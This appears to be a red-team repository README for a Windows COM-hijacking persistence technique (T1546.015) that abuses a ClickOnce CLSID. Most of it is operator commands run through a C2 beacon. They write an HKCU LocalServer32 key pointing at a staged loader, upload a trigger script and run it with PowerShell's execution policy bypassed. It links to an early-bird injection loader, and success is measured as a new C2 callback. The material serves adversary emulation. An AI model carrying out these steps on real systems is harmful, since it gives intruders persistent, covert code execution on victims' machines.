# T1546.015 — ClickOnce COM (LocalServer32)

Lab persist/exec for **authorized** Windows 10 work. Pair with the field note
`docs/04-persistence/clickonce-com.md` in [DonMorpheus/fieldnotes](https://github.com/DonMorpheus/fieldnotes).

Orphan CLSID used by ClickOnce’s `rundll32` client (CrowdStrike 2026). You **create** the key under HKCU — you do not overwrite oleacc `InprocServer32`. Contrast: [`T1546.015-com-treatas`](../T1546.015-com-treatas/).

| File | Role |
|------|------|
| `trigger_clickonce.ps1` | Smoke: `CoCreate` `{20FD4E26-8E0F-4F73-A0E0-F27B8C57BE6F}`. Loader that is **not** a COM server → often `0x80080005`; process may still start. |

CLSID (must match the registry write):

`{20FD4E26-8E0F-4F73-A0E0-F27B8C57BE6F}`

Point `LocalServer32` at **your** staged loader already on disk. **No live C2 hosts or binaries in this tree.** Loader source: [`maelstrom/early_bird_winhttp_loader.c`](../../maelstrom/early_bird_winhttp_loader.c) (`SERVER` = `CHANGE_ME`).

## Operator (user token / HKCU)

`rundll32 -sta {CLSID}` did **not** launch the loader in this lab. Use the script.

```text
shell reg add "HKCU\Software\Classes\CLSID\{20FD4E26-8E0F-4F73-A0E0-F27B8C57BE6F}\LocalServer32" /ve /t REG_SZ /d "C:\Windows\Temp\<staged-loader>.exe" /f
shell reg query "HKCU\Software\Classes\CLSID\{20FD4E26-8E0F-4F73-A0E0-F27B8C57BE6F}" /s
upload trigger_clickonce.ps1 C:\Users\<user>\Downloads\trigger_clickonce.ps1
shell powershell -NoProfile -ExecutionPolicy Bypass -File C:\Users\<user>\Downloads\trigger_clickonce.ps1
```

Success is a **new callback**, not `S_OK`. `80080005` (`CO_E_SERVER_EXEC_FAILURE`) is expected when the EXE never `CoRegisterClassObject`.

Real persist in the public write-up is the **next ClickOnce deployment**. CoCreate is the lab probe.

## Legal

Own lab / written RoE only. You own compliance.
